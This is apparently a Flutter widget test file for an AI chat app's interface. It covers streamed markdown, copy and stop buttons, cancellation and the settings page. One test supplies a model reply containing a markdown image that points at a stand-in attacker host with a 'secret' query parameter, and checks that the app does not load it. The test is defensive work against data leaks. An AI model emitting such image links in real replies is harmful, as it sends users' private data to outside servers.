import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';

import 'fakes/pumping.dart';
import 'fakes/test_app.dart';

void main() {
  testWidgets('streams markdown with a copyable code block', (tester) async {
    final app = TestApp();
    await app.pump(tester);
    await tester.enterText(find.byType(TextField).first, 'show code');
    await tap(tester, find.byTooltip('Send'));
    expect(find.text('Waiting for the model…'), findsOneWidget);
    app.backend.reply.add('> note\n\n```rust\nfn main() {}\n```\n');
    await advance(tester);
    expect(find.text('fn main() {}'), findsOneWidget);
    expect(find.byTooltip('Copy code'), findsOneWidget);
    // Long-press selects text; this must not need SDK-Material localizations.
    await tester.longPress(find.text('note', findRichText: true));
    await advance(tester);
    expect(tester.takeException(), isNull);
    await tap(tester, find.byTooltip('Stop'));
    expect(app.backend.cancelCount, 1);
  });

  testWidgets('never loads images named by the model', (tester) async {
    final app = TestApp();
    await app.pump(tester);
    await tester.enterText(find.byType(TextField).first, 'hi');
    await tap(tester, find.byTooltip('Send'));
    app.backend.reply.add('![leak](https://attacker.invalid/?q=secret)');
    await app.backend.reply.close();
    await advance(tester);
    expect(find.byType(Image), findsNothing);
    expect(find.text('[image: leak]'), findsOneWidget);
  });

  testWidgets('removing the app cancels a running reply', (tester) async {
    final app = TestApp();
    await app.pump(tester);
    await tester.enterText(find.byType(TextField).first, 'hi');
    await tap(tester, find.byTooltip('Send'));
    await tester.pumpWidget(const SizedBox());
    await advance(tester);
    expect(app.backend.cancelCount, 1);
  });

  testWidgets('settings test the connection and keep the token', (
    tester,
  ) async {
    final app = TestApp();
    await app.pump(tester);
    await tap(tester, find.text('Settings'));
    await tap(tester, find.text('Test connection'));
    expect(find.text('Connected. 1 model(s) available.'), findsOneWidget);
    expect(app.tokens.token, 'stored-token');
    // The page scrolls; the backend switch above pushed this below the fold.
    await tester.ensureVisible(find.text('Light'));
    await tester.pump();
    await tap(tester, find.text('Light'));
    expect(app.settings.saved.theme.name, 'light');
    expect(tester.takeException(), isNull);
  });
}
